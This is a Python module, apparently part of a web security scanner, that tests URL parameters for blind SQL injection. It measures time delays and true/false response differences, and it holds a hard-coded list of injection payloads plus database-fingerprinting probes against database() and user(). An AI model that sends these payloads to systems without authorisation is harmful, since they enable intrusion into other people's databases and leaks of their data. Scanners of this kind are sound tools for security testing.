"""
SQLi blind testing module.
Specialized module for detecting blind SQL injection vulnerabilities (time-based and boolean-based).
"""

import asyncio
import hashlib
import logging
import re
import statistics
import time
from datetime import datetime
from typing import Any, Dict, List, Optional, Set, Tuple, Union

import httpx

from src.utils.http_utils import get_headers

from .detectors.types import DatabaseType, SQLiTechnique, get_payloads_by_technique

logger = logging.getLogger(__name__)


class BlindSQLiTester:
    """Standard blind SQL injection tester with sophisticated time and boolean-based techniques."""

    def __init__(self, client: httpx.AsyncClient, session_manager=None):
        """
        Initialize blind SQL injection tester.

        Args:
            client: HTTPX client for making requests
            session_manager: Optional session manager for maintaining session
        """
        self.client = client
        self.session_manager = session_manager
        self.baseline_stats = {}  # Cache of baseline response stats

        # Configurable settings
        self.time_samples = 2  # Reduced from 3 to 2 for faster testing
        self.time_delay_confidence_threshold = 1.5  # Standard deviations above baseline
        self.boolean_confidence_threshold = (
            0.7  # Difference score (0-1) for boolean detection
        )
        self.max_retry_attempts = 2  # Retry attempts for inconsistent results

    async def test_time_based(
        self, url: str, param: str, method: str = "GET", json_mode: bool = False
    ) -> Dict[str, Any]:
        """
        Test for time-based blind SQL injection.

        Args:
            url: Target URL
            param: Parameter to test
            method: HTTP method to use
            json_mode: Whether to send data as JSON

        Returns:
            Dictionary with test results
        """
        logger.debug(
            f"Testing time-based blind SQLi on {url}, param={param}, method={method}"
        )

        result: Dict[str, Any] = {
            "vulnerable": False,
            "confidence": 0,
            "evidence": [],
            "technique": SQLiTechnique.TIME_BASED,
            "successful_payload": None,
            "timing_data": {},
        }

        # First, establish baseline response time
        baseline_key = f"{url}:{param}:{method}:{json_mode}"
        baseline = await self._get_baseline_timing(
            url, param, method, json_mode, baseline_key
        )

        # Get time-based payloads for testing
        time_payloads = get_payloads_by_technique(SQLiTechnique.TIME_BASED)

        for payload in time_payloads:
            # Extract expected delay from payload
            expected_delay = self._extract_delay_from_payload(payload.value)
            if not expected_delay:
                expected_delay = 5.0  # Default expected delay

            logger.debug(
                f"Testing time payload: {payload.value[:50]} (expected delay: {expected_delay}s)"
            )

            # Collect timing samples
            timing_samples = []

            for i in range(self.time_samples):
                try:
                    headers = get_headers(
                        session_manager=self.session_manager, deterministic=True
                    )
                    params = (
                        {param: payload.value}
                        if method == "GET" and not json_mode
                        else None
                    )
                    data = (
                        {param: payload.value}
                        if method == "POST" and not json_mode
                        else None
                    )
                    json_data = {param: payload.value} if json_mode else None

                    start_time = time.time()

                    if method == "GET":
                        response = await self.client.get(
                            url, params=params, headers=headers
                        )
                    else:
                        response = await self.client.post(
                            url,
                            params=None if json_mode else params,
                            data=data,
                            json=json_data,
                            headers=headers,
                        )

                    elapsed = time.time() - start_time
                    timing_samples.append(elapsed)

                    logger.debug(f"Sample {i+1}: {elapsed:.2f}s")

                    # Introduce small delay between samples
                    await asyncio.sleep(0.2)  # Reduced from 0.5s to 0.2s

                except Exception as e:
                    logger.error(f"Error testing time-based payload: {e}")

            # Analyze timing results if we have enough samples
            if timing_samples:
                mean_time = statistics.mean(timing_samples)

                # Calculate z-score compared to baseline
                if baseline["std_dev"] > 0:
                    z_score = (mean_time - baseline["mean"]) / baseline["std_dev"]
                else:
                    z_score = mean_time / max(0.1, baseline["mean"])

                result["timing_data"][payload.value] = {
                    "samples": timing_samples,
                    "mean": mean_time,
                    "baseline_mean": baseline["mean"],
                    "z_score": z_score,
                    "expected_delay": expected_delay,
                }

                # Check if timing indicates vulnerability
                if mean_time > baseline["mean"] + expected_delay * 0.7:
                    confidence = min(100, 50 + (z_score * 10))

                    if confidence > result["confidence"]:
                        result["vulnerable"] = True
                        result["confidence"] = confidence
                        result["successful_payload"] = payload.value
                        result["evidence"].append(
                            f"Timing anomaly: {mean_time:.2f}s vs baseline {baseline['mean']:.2f}s "
                            f"(z-score: {z_score:.2f})"
                        )

        if result["vulnerable"]:
            payload_sample = str(result.get("successful_payload") or "")[:50]
            logger.warning(
                f"Time-based blind SQLi detected in {url}, param={param} "
                f"with confidence {result['confidence']}% "
                f"(payload: {payload_sample}...)"
            )
        else:
            logger.info(f"No time-based blind SQLi detected in {url}, param={param}")

        return result

    async def test_boolean_based(
        self, url: str, param: str, method: str = "GET", json_mode: bool = False
    ) -> Dict[str, Any]:
        """
        Test for boolean-based blind SQL injection using advanced techniques.

        Args:
            url: Target URL
            param: Parameter to test
            method: HTTP method
            json_mode: Whether to use JSON data

        Returns:
            Dictionary with test results
        """
        logger.debug(
            f"Testing boolean-based blind SQLi on {url}, param={param}, method={method}"
        )

        result: Dict[str, Any] = {
            "vulnerable": False,
            "confidence": 0,
            "evidence": [],
            "technique": SQLiTechnique.BOOLEAN_BASED,
            "successful_payload": None,
            "response_pairs": [],
        }

        # Get boolean test pairs - each pair contains [true_condition, false_condition]
        boolean_pairs = self._get_boolean_test_pairs()

        # Neutral baseline for comparison
        baseline_response = await self._get_neutral_response(
            url, param, method, json_mode
        )
        if not baseline_response:
            logger.error("Failed to get baseline response for boolean testing")
            return result

        # Test each boolean pair
        for true_payload, false_payload in boolean_pairs:
            logger.debug(
                f"Testing boolean pair: [{true_payload[:30]}...] vs [{false_payload[:30]}...]"
            )

            try:
                # Get responses for true and false conditions
                true_response = await self._send_test_request(
                    url, param, true_payload, method, json_mode
                )

                false_response = await self._send_test_request(
                    url, param, false_payload, method, json_mode
                )

                if not true_response or not false_response:
                    continue

                # Calculate response differences
                diff_true_false = self._calculate_response_difference(
                    true_response, false_response
                )
                diff_true_baseline = self._calculate_response_difference(
                    true_response, baseline_response
                )
                diff_false_baseline = self._calculate_response_difference(
                    false_response, baseline_response
                )

                pair_data = {
                    "true_payload": true_payload,
                    "false_payload": false_payload,
                    "diff_true_false": diff_true_false,
                    "diff_true_baseline": diff_true_baseline,
                    "diff_false_baseline": diff_false_baseline,
                    "true_response_info": self._get_response_info(true_response),
                    "false_response_info": self._get_response_info(false_response),
                }

                result["response_pairs"].append(pair_data)

                # Check if differences indicate boolean-based injection
                if diff_true_false > self.boolean_confidence_threshold and (
                    diff_true_baseline > 0.2 or diff_false_baseline > 0.2
                ):
                    # Calculate confidence based on difference magnitude
                    confidence = min(100, int(diff_true_false * 80 + 20))

                    if confidence > result["confidence"]:
                        result["vulnerable"] = True
                        result["confidence"] = confidence
                        result["successful_payload"] = (
                            f"{true_payload} / {false_payload}"
                        )
                        result["evidence"].append(
                            f"Boolean condition differentiation: {diff_true_false:.2f} difference between "
                            f"true/false conditions"
                        )

                        # Check for potential data exfiltration capabilities
                        if confidence >= 80:
                            await self._test_data_exfiltration(
                                url, param, method, json_mode, result
                            )

            except Exception as e:
                logger.error(f"Error testing boolean pair: {e}")

        if result["vulnerable"]:
            logger.warning(
                f"Boolean-based blind SQLi detected in {url}, param={param} "
                f"with confidence {result['confidence']}%"
            )
        else:
            logger.info(f"No boolean-based blind SQLi detected in {url}, param={param}")

        return result

    async def _get_baseline_timing(
        self, url: str, param: str, method: str, json_mode: bool, cache_key: str
    ) -> Dict[str, Any]:
        """
        Establish baseline timing for the target URL.

        Args:
            url: Target URL
            param: Parameter name
            method: HTTP method
            json_mode: Whether to use JSON data
            cache_key: Cache key for storing baseline

        Returns:
            Dictionary with baseline timing statistics
        """
        if cache_key in self.baseline_stats:
            return self.baseline_stats[cache_key]

        # Collect multiple timing samples with neutral payload
        samples = []
        for _ in range(max(5, self.time_samples)):
            try:
                headers = get_headers(
                    session_manager=self.session_manager, deterministic=True
                )
                params = {param: "1"} if method == "GET" and not json_mode else None
                data = {param: "1"} if method == "POST" and not json_mode else None
                json_data = {param: "1"} if json_mode else None

                start_time = time.time()

                if method == "GET":
                    response = await self.client.get(
                        url, params=params, headers=headers
                    )
                else:
                    response = await self.client.post(
                        url,
                        params=None if json_mode else params,
                        data=data,
                        json=json_data,
                        headers=headers,
                    )

                elapsed = time.time() - start_time
                samples.append(elapsed)

                # No delay needed for baseline - removed to speed up testing

            except Exception as e:
                logger.error(f"Error collecting baseline timing sample: {e}")

        # Calculate statistics
        if samples:
            baseline = {
                "mean": statistics.mean(samples),
                "median": statistics.median(samples),
                "std_dev": statistics.stdev(samples) if len(samples) > 1 else 0.1,
                "min": min(samples),
                "max": max(samples),
                "samples": samples,
            }
        else:
            # Default baseline if no samples could be collected
            baseline = {
                "mean": 0.5,
                "median": 0.5,
                "std_dev": 0.1,
                "min": 0.4,
                "max": 0.6,
                "samples": [0.5],
            }

        logger.debug(
            f"Baseline timing for {url}: mean={baseline['mean']:.3f}s, "
            f"median={baseline['median']:.3f}s, std_dev={baseline['std_dev']:.3f}s"
        )

        self.baseline_stats[cache_key] = baseline
        return baseline

    async def _get_neutral_response(
        self, url: str, param: str, method: str, json_mode: bool
    ) -> Optional[httpx.Response]:
        """
        Get neutral response for the target URL.

        Args:
            url: Target URL
            param: Parameter name
            method: HTTP method
            json_mode: Whether to use JSON data

        Returns:
            Response object or None if request failed
        """
        try:
            headers = get_headers(
                session_manager=self.session_manager, deterministic=True
            )
            params = {param: "1"} if method == "GET" and not json_mode else None
            data = {param: "1"} if method == "POST" and not json_mode else None
            json_data = {param: "1"} if json_mode else None

            if method == "GET":
                return await self.client.get(url, params=params, headers=headers)
            else:
                return await self.client.post(
                    url,
                    params=None if json_mode else params,
                    data=data,
                    json=json_data,
                    headers=headers,
                )
        except Exception as e:
            logger.error(f"Error getting neutral response: {e}")
            return None

    async def _send_test_request(
        self, url: str, param: str, payload: str, method: str, json_mode: bool
    ) -> Optional[httpx.Response]:
        """
        Send test request with payload.

        Args:
            url: Target URL
            param: Parameter name
            payload: Payload to test
            method: HTTP method
            json_mode: Whether to use JSON data

        Returns:
            Response object or None if request failed
        """
        try:
            headers = get_headers(
                session_manager=self.session_manager, deterministic=True
            )
            params = {param: payload} if method == "GET" and not json_mode else None
            data = {param: payload} if method == "POST" and not json_mode else None
            json_data = {param: payload} if json_mode else None

            if method == "GET":
                return await self.client.get(url, params=params, headers=headers)
            else:
                return await self.client.post(
                    url,
                    params=None if json_mode else params,
                    data=data,
                    json=json_data,
                    headers=headers,
                )
        except Exception as e:
            logger.error(f"Error sending test request: {e}")
            return None

    def _extract_delay_from_payload(self, payload: str) -> Optional[float]:
        """
        Extract expected delay time from a time-based payload.

        Args:
            payload: Time-based payload

        Returns:
            Expected delay in seconds, or None if not determinable
        """
        # Common time functions and their parameters
        time_patterns = [
            (r"SLEEP\s*\(\s*(\d+)\s*\)", 1.0),  # SLEEP(n) - direct seconds
            (r"BENCHMARK\s*\(\s*(\d+)\s*,", 0.00001),  # BENCHMARK(n, ...) - iterations
            (r"pg_sleep\s*\(\s*(\d+)\s*\)", 1.0),  # pg_sleep(n) - direct seconds
            (
                r'WAITFOR\s+DELAY\s+[\'"]\s*0:0:(\d+)\s*[\'"]',
                1.0,
            ),  # WAITFOR DELAY '0:0:n' - seconds
        ]

        for pattern, multiplier in time_patterns:
            match = re.search(pattern, payload, re.IGNORECASE)
            if match:
                try:
                    value = int(match.group(1))
                    return value * multiplier
                except ValueError:
                    pass  # Logged above or intentional skip

        return None

    def _get_boolean_test_pairs(self) -> List[Tuple[str, str]]:
        """
        Get pairs of boolean test conditions (true/false).

        Returns:
            List of tuples, each containing (true_condition, false_condition)
        """
        return [
            # Basic pairs
            ("' OR 1=1--", "' OR 1=2--"),
            ("' OR '1'='1'--", "' OR '1'='2'--"),
            ("' OR 'a'='a'--", "' OR 'a'='b'--"),
            ("' OR 1 LIKE 1--", "' OR 1 LIKE 2--"),
            # SQL function pairs
            ("' OR length('abc')=3--", "' OR length('abc')=4--"),
            ("' OR substring('abc',1,1)='a'--", "' OR substring('abc',1,1)='b'--"),
            ("' OR ascii('A')=65--", "' OR ascii('A')=66--"),
            # Standard logical pairs
            ("' OR (select 1)=1--", "' OR (select 1)=2--"),
            ("' OR exists(select 1)--", "' OR not exists(select 1)--"),
            ("' OR 3>2--", "' OR 3<2--"),
            # Database-specific pairs
            ("' OR @@version>0--", "' OR @@version<0--"),  # MySQL/MSSQL
            ("' OR pg_sleep(0)>=0--", "' OR pg_sleep(0)<0--"),  # PostgreSQL
            (
                "' OR user LIKE '%'--",
                "' OR user LIKE 'impossible_%'--",
            ),  # Common in all DBs
        ]

    def _calculate_response_difference(
        self, response1: httpx.Response, response2: httpx.Response
    ) -> float:
        """
        Calculate difference score between two responses.

        Args:
            response1: First response
            response2: Second response

        Returns:
            Difference score (0.0-1.0) where higher means more different
        """
        differences = []

        # Status code difference
        if response1.status_code != response2.status_code:
            differences.append(0.3)

        # Content length difference (normalized)
        len1 = len(response1.text)
        len2 = len(response2.text)
        if len1 > 0 or len2 > 0:
            len_diff = abs(len1 - len2) / max(1, max(len1, len2))
            differences.append(min(0.4, len_diff))

        # Content similarity - use a simple approach
        # For a more advanced implementation, consider using difflib or Levenshtein distance
        hash1 = hashlib.md5(response1.text.encode()).hexdigest()
        hash2 = hashlib.md5(response2.text.encode()).hexdigest()
        if hash1 != hash2:
            differences.append(0.2)

            # Optimize: Check only first 10KB and max 200 lines to prevent slowdown
            MAX_COMPARISON_SIZE = 10000
            MAX_LINES = 200
            
            lines1 = response1.text[:MAX_COMPARISON_SIZE].splitlines()[:MAX_LINES]
            lines2 = response2.text[:MAX_COMPARISON_SIZE].splitlines()[:MAX_LINES]

            if lines1 and lines2:
                # Get percentage of different lines
                unique_lines = set(lines1) ^ set(lines2)
                line_diff_pct = len(unique_lines) / max(len(lines1), len(lines2))
                differences.append(min(0.2, line_diff_pct))

        return sum(differences)

    def _get_response_info(self, response: httpx.Response) -> Dict[str, Any]:
        """
        Extract key information from response for analysis.

        Args:
            response: HTTP response

        Returns:
            Dictionary with response metadata
        """
        return {
            "status": response.status_code,
            "length": len(response.text),
            "headers": dict(response.headers),
            "content_type": response.headers.get("content-type", ""),
            "hash": hashlib.md5(response.text.encode()).hexdigest(),
        }

    async def _test_data_exfiltration(
        self, url: str, param: str, method: str, json_mode: bool, result: Dict[str, Any]
    ) -> None:
        """
        Test if vulnerable parameter can be used for data exfiltration.

        Args:
            url: Target URL
            param: Parameter name
            method: HTTP method
            json_mode: Whether to use JSON data
            result: Result dictionary to update with findings
        """
        # Database fingerprinting payloads to try
        exfil_tests = [
            (
                "' OR (SELECT CASE WHEN (LENGTH(database())=1) THEN 1 ELSE 0 END)=1--",
                "database length = 1",
            ),
            (
                "' OR (SELECT CASE WHEN (LENGTH(database())>5) THEN 1 ELSE 0 END)=1--",
                "database length > 5",
            ),
            (
                "' OR (SELECT CASE WHEN (LENGTH(user())>0) THEN 1 ELSE 0 END)=1--",
                "user length > 0",
            ),
            (
                "' OR (SELECT CASE WHEN (ASCII(SUBSTRING(database(),1,1))>100) THEN 1 ELSE 0 END)=1--",
                "first char > 100",
            ),
        ]

        for payload, description in exfil_tests:
            try:
                true_response = await self._send_test_request(
                    url, param, payload, method, json_mode
                )

                # Replace condition to make it false
                false_payload = payload.replace("THEN 1 ELSE 0", "THEN 0 ELSE 1")
                false_response = await self._send_test_request(
                    url, param, false_payload, method, json_mode
                )

                if true_response and false_response:
                    diff = self._calculate_response_difference(
                        true_response, false_response
                    )
                    if diff > 0.3:
                        result["evidence"].append(
                            f"Data exfiltration possible: {description} test successful"
                        )
                        result["confidence"] = min(100, result["confidence"] + 10)
                        break

            except Exception as e:
                logger.debug(f"Error testing data exfiltration: {e}")
                # Continue with next test
